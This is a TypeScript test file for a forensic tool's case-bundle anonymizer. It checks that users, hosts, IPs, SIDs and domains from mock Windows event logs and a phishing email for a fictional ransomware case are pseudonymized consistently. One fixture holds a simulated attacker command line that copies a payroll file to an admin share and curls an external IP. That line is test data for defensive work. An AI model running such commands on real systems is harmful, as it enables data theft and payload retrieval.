import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import { defaultSettings, getDb, RemnDB, setDb, type Case } from '../../db/schema'
import { restoreCaseBundle, writeCaseBundle } from '../caseBundle'
import { anonymizeCaseBundle, reidentify, type AnonymizeBundleOptions } from './bundle'
import { Anonymizer } from './engine'
import { compressV6, expandV6, Pseudonymizer } from './pseudonyms'

vi.mock('../../state/store', () => ({ toast: vi.fn(), useStore: { getState: () => ({ setCurrentCase: vi.fn(), bumpRules: vi.fn() }) } }))

let db: RemnDB
let kase: Case
const SID = 'S-1-5-21-1004336348-1177238915-682003330'
const RAW = `<Event><System><Computer>WS-0042.acme.local</Computer></System><EventData><Data Name="TargetUserName">jdupont</Data><Data Name="TargetDomainName">ACME</Data><Data Name="TargetUserSid">${SID}-1107</Data><Data Name="IpAddress">10.20.30.41</Data><Data Name="WorkstationName">LAPTOP-FIN7</Data></EventData></Event>`

beforeEach(async () => {
  db = new RemnDB(`anon-${Math.random()}`)
  setDb(db)
  kase = {
    id: 1,
    name: 'ACME ransomware',
    analyst: 'Claire Martin',
    createdAt: 1,
    updatedAt: 1,
    storage: 'browser',
    settings: { ...defaultSettings(), internalDomains: ['acme-corp.fr'], vipNames: ['Pierre Lefebvre'], internalIps: ['10.20.30.0/24'] },
  }
  await db.cases.add(kase)
  await db.evidence.add({ id: 9, caseId: 1, name: 'WS-0042-Security.evtx', kind: 'evtx', status: 'done', count: 3 } as never)
  await db.evidence.add({ id: 10, caseId: 1, name: 'inbox.mbox', kind: 'mail', status: 'done', count: 1 } as never)
  await db.events.bulkAdd([
    {
      id: 80,
      caseId: 1,
      evidenceId: 9,
      ts: 1,
      eventId: 4624,
      computer: 'WS-0042.acme.local',
      targetUser: 'jdupont',
      targetDomain: 'ACME',
      ipAddress: '10.20.30.41',
      workstation: 'LAPTOP-FIN7',
      logonType: 3,
      raw: RAW,
      data: { TargetUserName: 'jdupont', TargetUserSid: `${SID}-1107`, TargetDomainName: 'ACME', IpAddress: '10.20.30.41' },
    },
    {
      id: 81,
      caseId: 1,
      evidenceId: 9,
      ts: 2,
      eventId: 4688,
      computer: 'WS-0042.acme.local',
      subjectUser: 'jdupont',
      commandLine: 'net use \\\\FILESRV01\\finance /user:ACME\\jdupont & copy C:\\Users\\jdupont\\Documents\\paie.xlsx \\\\10.20.30.7\\c$ & curl http://185.220.101.4/x',
      processName: 'C:\\Windows\\System32\\cmd.exe',
      data: { SubjectUserSid: `${SID}-500`, SubjectUserName: 'Administrator', SubjectLogonId: '0x3e7' },
    },
    {
      id: 82,
      caseId: 1,
      evidenceId: 9,
      ts: 3,
      eventId: 0,
      recordKind: 'event',
      artifactType: 'ual',
      targetUser: 'jean.dupont@acme-corp.fr',
      ipAddress: '2a01:cb00:1234:5600::1',
      data: { UserId: 'jean.dupont@acme-corp.fr', OrganizationId: '6f1e3a2b-0c4d-4e5f-8a9b-0c1d2e3f4a5b', ClientIP: '185.220.101.4', UserAgent: 'Mozilla/5.0' },
    },
  ] as never)
  await db.mails.add({
    id: 70,
    caseId: 1,
    evidenceId: 10,
    subject: 'Facture ACME - Pierre Lefebvre',
    fromName: 'Comptabilité',
    fromAddr: 'billing@evil-invoices.com',
    fromDomain: 'evil-invoices.com',
    risk: 80,
    to: [{ name: 'Jean Dupont', addr: 'jean.dupont@acme-corp.fr', domain: 'acme-corp.fr' }],
    cc: [],
    bcc: [],
    originIp: '185.220.101.4',
    messageId: '<abc123@mail.acme-corp.fr>',
  } as never)
  await db.mailBodies.put({
    mailId: 70,
    caseId: 1,
    bodyText: 'Bonjour Jean, merci de régler. Voir https://acme-corp-secure.com/pay',
    bodyHtml: '<p>Bonjour Jean</p>',
    headersText: 'Received: from mx.acme-corp.fr (10.20.30.9)',
    visibleText: null,
  })
  await db.findings.add({
    id: 90,
    caseId: 1,
    key: 'win-admin-share-access|81',
    ruleId: 'win-admin-share-access',
    title: 'Admin share accessed by jdupont on WS-0042',
    source: 'events',
    refs: [81],
    entities: { user: 'jdupont', host: 'WS-0042', ip: '10.20.30.7' },
    status: 'new',
  } as never)
  await db.caseNotes.add({ id: 10, caseId: 1, text: 'jdupont (Jean Dupont) logged on to WS-0042 from 10.20.30.41; SID ' + SID + '-1107', link: { source: 'events', id: 80 } } as never)
  await db.kv.bulkPut([
    { key: 'chains-1', value: { chains: [{ id: 'chain-jean.dupont@acme-corp.fr-70', identity: 'jean.dupont@acme-corp.fr', seed: { id: 70 }, steps: [{ source: 'events', id: 82, refs: [82] }] }] } },
    { key: 'chain-reviews-1', value: { 'chain-jean.dupont@acme-corp.fr-70': { verdict: 'malicious', narrative: 'Jean Dupont clicked; token reused from 185.220.101.4' } } },
  ])
})
afterEach(async () => {
  await db.delete()
  setDb(null)
})

async function bundle(): Promise<File> {
  const chunks: string[] = []
  await writeCaseBundle(kase, { write: async (t) => void chunks.push(t) })
  return new File(chunks, 'case.remn.ndjson')
}

async function anonymize(options: AnonymizeBundleOptions = {}) {
  const chunks: string[] = []
  const result = await anonymizeCaseBundle(await bundle(), { write: async (t) => void chunks.push(t) }, options)
  return { text: chunks.join(''), file: new File(chunks, 'anon.remn.ndjson'), ...result }
}

const SECRETS = [
  'jdupont',
  'jean.dupont',
  'Jean Dupont',
  'Dupont',
  'acme',
  'ACME',
  'WS-0042',
  'LAPTOP-FIN7',
  'FILESRV01',
  '10.20.30.41',
  '10.20.30.7',
  '1004336348',
  '6f1e3a2b-0c4d',
  'Pierre Lefebvre',
  'Claire Martin',
]

describe('anonymized case bundle', () => {
  it('leaves none of the organisation names anywhere in the package', async () => {
    const { text } = await anonymize({ terms: ['paie'] })
    for (const s of SECRETS) expect(text.toLowerCase().includes(s.toLowerCase()), s).toBe(false)
    expect(text).not.toContain('paie.xlsx')
    // what the investigation needs stays
    for (const s of ['win-admin-share-access', 'C:\\\\Windows\\\\System32\\\\cmd.exe', 'Administrator', 'evil-invoices.com', '185.220.101.4', '0x3e7', 'Mozilla/5.0']) expect(text, s).toContain(s)
  })

  it('maps each name the same way in every field, raw XML, free text and keys', async () => {
    const { text } = await anonymize()
    const rows = text
      .trim()
      .split('\n')
      .map((l) => JSON.parse(l))
    const events = rows.filter((r) => r.table === 'events').map((r) => r.row)
    const e80 = events.find((e) => e.id === 80)
    const user = e80.targetUser as string
    expect(user).toMatch(/^user-[0-9a-f]{6,}$/)
    expect(e80.data.TargetUserName).toBe(user)
    expect(e80.raw).toContain(`>${user}<`)
    const host = (e80.computer as string).split('.')[0]
    expect(host).toMatch(/^HOST-[0-9A-F]{6,}$/)
    expect(e80.raw).toContain(`<Computer>${e80.computer}</Computer>`)
    // NetBIOS domain, DNS domain label and the client's domain label are one token
    expect(e80.targetDomain).toMatch(/^ORG-[0-9A-F]{6,}$/)
    expect((e80.computer as string).toLowerCase()).toContain(`.${e80.targetDomain.toLowerCase()}.local`)
    const finding = rows.find((r) => r.table === 'findings').row
    expect(finding.entities.user).toBe(user)
    expect(finding.entities.host).toBe(host)
    expect(finding.title).toContain(user)
    const note = rows.find((r) => r.table === 'caseNotes').row.text as string
    expect(note).toContain(user)
    expect(note).toContain(e80.ipAddress)
    // the command line's share host, profile path and account
    const cmd = events.find((e) => e.id === 81).commandLine as string
    expect(cmd).toContain(`C:\\Users\\${user}\\Documents`)
    expect(cmd).toContain(`/user:${e80.targetDomain}\\${user}`)
    expect(cmd).not.toContain('FILESRV01')
    // the chain id and the review keyed by it stay the same string
    const chains = rows.find((r) => r.table === 'kv' && r.row.key === 'chains-1').row.value.chains[0]
    const reviews = rows.find((r) => r.table === 'kv' && r.row.key === 'chain-reviews-1').row.value
    expect(Object.keys(reviews)).toEqual([chains.id])
    expect(chains.id).toBe(`chain-${chains.identity}-70`)
  })

  it('keeps subnets, private ranges, RIDs and the rule ids findings join on', async () => {
    const { text } = await anonymize()
    const rows = text
      .trim()
      .split('\n')
      .map((l) => JSON.parse(l))
    const events = rows.filter((r) => r.table === 'events').map((r) => r.row)
    const ip = events.find((e) => e.id === 80).ipAddress as string
    expect(ip).toMatch(/^10\.\d+\.\d+\.\d+$/)
    const share = /\\\\(10\.\d+\.\d+\.\d+)\\c\$/.exec(events.find((e) => e.id === 81).commandLine)![1]
    expect(share.split('.').slice(0, 3)).toEqual(ip.split('.').slice(0, 3))
    expect(events.find((e) => e.id === 80).data.TargetUserSid).toMatch(/^S-1-5-21-\d+-\d+-\d+-1107$/)
    expect(events.find((e) => e.id === 81).data.SubjectUserSid).toMatch(/^S-1-5-21-\d+-\d+-\d+-500$/)
    expect(events.find((e) => e.id === 81).data.SubjectUserSid.replace(/-500$/, '')).toBe(events.find((e) => e.id === 80).data.TargetUserSid.replace(/-1107$/, ''))
    const finding = rows.find((r) => r.table === 'findings').row
    expect(finding).toMatchObject({ key: 'win-admin-share-access|81', ruleId: 'win-admin-share-access' })
    const header = rows[0]
    expect(header.case.name).toMatch(/\(anonymized\)$/)
    expect(header.case.settings.internalIps).toEqual([`${ip.split('.').slice(0, 3).join('.')}.0/24`])
    expect(header.anonymized.keyId).toMatch(/^[0-9a-f]{12}$/)
  })

  it('imports as a case whose findings, notes and chain reviews still join', async () => {
    const { file } = await anonymize({ passphrase: 'correct horse battery staple' })
    const id = await restoreCaseBundle(file)
    const restored = await getDb().cases.get(id)
    expect(restored?.name).toContain('(anonymized)')
    const finding = (await getDb().findings.where('caseId').equals(id).toArray())[0]
    const event = (await getDb().events.where('caseId').equals(id).toArray()).find((e) => e.eventId === 4688)!
    expect(finding.refs).toEqual([event.id])
    const reviews = (await getDb().kv.get(`chain-reviews-${id}`))?.value as Record<string, unknown>
    const chains = (await getDb().kv.get(`chains-${id}`))?.value as { chains: { id: string }[] }
    expect(Object.keys(reviews)).toEqual([chains.chains[0].id])
  })

  it('gives the same pseudonyms for the same passphrase, and others for another', async () => {
    const a = await anonymize({ passphrase: 'one long passphrase' })
    const b = await anonymize({ passphrase: 'one long passphrase' })
    const c = await anonymize({ passphrase: 'another passphrase' })
    const user = (r: { map: { entries: { original: string; pseudonym: string }[] } }) => r.map.entries.find((e) => e.original === 'jdupont')!.pseudonym
    expect(user(a)).toBe(user(b))
    expect(user(a)).not.toBe(user(c))
    expect(a.map.keyId).toBe(b.map.keyId)
    expect(a.map.keyId).not.toBe(c.map.keyId)
  }, 20_000)

  it('replaces internet addresses and external domains only when asked', async () => {
    const { text, map } = await anonymize({ external: true })
    expect(text).not.toContain('185.220.101.4')
    expect(text).not.toContain('evil-invoices')
    expect(text).toMatch(/198\.(18|19)\.\d+\.\d+/)
    expect(text).toContain('Mozilla/5.0')
    // the map reads a pseudonymized sentence back
    const rows = text
      .trim()
      .split('\n')
      .map((l) => JSON.parse(l))
    const note = rows.find((r) => r.table === 'caseNotes').row.text as string
    expect(reidentify(note, map)).toBe('jdupont (Jean Dupont) logged on to WS-0042 from 10.20.30.41; SID ' + SID + '-1107')
  })

  it('leaves out raw XML, mail HTML and headers when asked', async () => {
    const { text } = await anonymize({ dropRaw: true })
    expect(text).not.toContain('"raw"')
    expect(text).not.toContain('"bodyHtml"')
    expect(text).not.toContain('"headersText"')
    expect(text).toContain('"bodyText"')
  })

  it('refuses a bundle that is already anonymized or damaged', async () => {
    const { file } = await anonymize()
    await expect(anonymizeCaseBundle(file, { write: async () => undefined })).rejects.toThrow(/already anonymized/)
    const original = await (await bundle()).text()
    const damaged = new File([original.replace('jdupont', 'jdupond')], 'x.ndjson')
    await expect(anonymizeCaseBundle(damaged, { write: async () => undefined })).rejects.toThrow(/hash mismatch/)
  })
})

describe('pseudonyms', () => {
  it('permutes private IPv4 addresses inside their range, keeping subnets, and keeps special ones', async () => {
    const p = await Pseudonymizer.create(new Uint8Array(32).fill(7))
    const a = p.ipv4('192.168.10.20', false)
    const b = p.ipv4('192.168.10.21', false)
    expect(a.startsWith('192.168.')).toBe(true)
    expect(a.split('.')[2]).toBe(b.split('.')[2])
    expect(a).not.toBe(b)
    expect(p.ipv4('192.168.10.255', false).endsWith('.255')).toBe(true)
    for (const keep of ['127.0.0.1', '0.0.0.0', '255.255.255.255', '224.0.0.251', '8.8.8.8', '203.0.113.5']) expect(p.ipv4(keep, false)).toBe(keep)
    expect(p.ipv4('8.8.8.8', true)).toMatch(/^198\.1[89]\./)
    // a bijection: 254 hosts give 254 distinct addresses
    const seen = new Set<string>()
    for (let i = 1; i < 255; i++) seen.add(p.ipv4(`10.0.0.${i}`, false))
    expect(seen.size).toBe(254)
  })

  it('reads and writes IPv6 and keeps the scope of an internal one', async () => {
    expect(expandV6('fe80::1')).toEqual([0xfe80, 0, 0, 0, 0, 0, 0, 1])
    expect(expandV6('::ffff:10.1.2.3')).toEqual([0, 0, 0, 0, 0, 0xffff, 0x0a01, 0x0203])
    expect(expandV6('12:30:45')).toBeNull()
    expect(compressV6([0x2001, 0xdb8, 0, 0, 0, 0, 0, 1])).toBe('2001:db8::1')
    const p = await Pseudonymizer.create(new Uint8Array(32).fill(1))
    expect(p.ipv6('fe80::1c2b:3a4d:5e6f:7081', false)).toMatch(/^fe80:/)
    expect(p.ipv6('2a01:cb00::1', false)).toBe('2a01:cb00::1')
    expect(p.ipv6('2a01:cb00::1', true)).toMatch(/^2001:db8:/)
    expect(p.ipv6('::ffff:10.1.2.3', false)).toMatch(/^::ffff:10\./)
    expect(p.mac('00:1A:2B:3C:4D:5E')).toMatch(/^00:1A:2B:[0-9A-F]{2}:[0-9A-F]{2}:[0-9A-F]{2}$/)
    expect(p.guid('{6F1E3A2B-0C4D-4E5F-8A9B-0C1D2E3F4A5B}')).toMatch(/^\{[0-9A-F]{8}-[0-9A-F]{4}-4[0-9A-F]{3}-[89AB][0-9A-F]{3}-[0-9A-F]{12}\}$/)
  })
})

describe('hostile text', () => {
  // the scanner is built at run time from the names a case holds (test/regexTiming.test.ts lists it as timed here)
  const N = 100_000
  const runs = [
    'a'.repeat(N),
    'a.'.repeat(N / 2),
    'a-'.repeat(N / 2),
    'a@'.repeat(N / 2),
    'a.b@'.repeat(N / 4),
    '1.'.repeat(N / 2),
    '1.1.1.'.repeat(N / 6),
    ':'.repeat(N),
    'a:'.repeat(N / 2),
    '1:'.repeat(N / 2),
    'ab:'.repeat(N / 3),
    'S-1-5-21-' + '1-'.repeat(N / 2),
    '\\\\'.repeat(N / 2),
    'ws-0042.'.repeat(N / 8),
    'x.acme.'.repeat(N / 7),
    'acme[.]'.repeat(N / 7),
    'CN=a,'.repeat(N / 5),
    'DC=a,'.repeat(N / 5),
    '/Users/'.repeat(N / 7),
    'jdupont'.repeat(N / 7),
    'Jean Dupont '.repeat(N / 12),
    '00:1a:'.repeat(N / 6),
    '{6f1e3a2b-'.repeat(N / 10),
  ]
  it.each(runs.map((r) => [r.slice(0, 12), r]))('rewrites %s… in linear time', async (_, run) => {
    const p = await Pseudonymizer.create(new Uint8Array(32))
    const a = new Anonymizer(p, { external: true, terms: ['acme'] })
    a.learn('case', { settings: { internalDomains: ['acme.local'] } })
    a.learn('events', { computer: 'WS-0042.acme.local', targetUser: 'jdupont', displayName: 'Jean Dupont', tenantId: '6f1e3a2b-0c4d-4e5f-8a9b-0c1d2e3f4a5b', fromDomain: 'evil.example' })
    a.learn('findings', { ruleId: 'win-x' })
    let t = performance.now()
    a.learn('events', { message: run })
    a.finish()
    expect(performance.now() - t).toBeLessThan(400)
    t = performance.now()
    a.text(run)
    expect(performance.now() - t).toBeLessThan(400)
    t = performance.now()
    reidentify(run, { entries: [{ type: 'user', original: 'x', pseudonym: 'user-abcdef' }] })
    expect(performance.now() - t).toBeLessThan(400)
  })
})
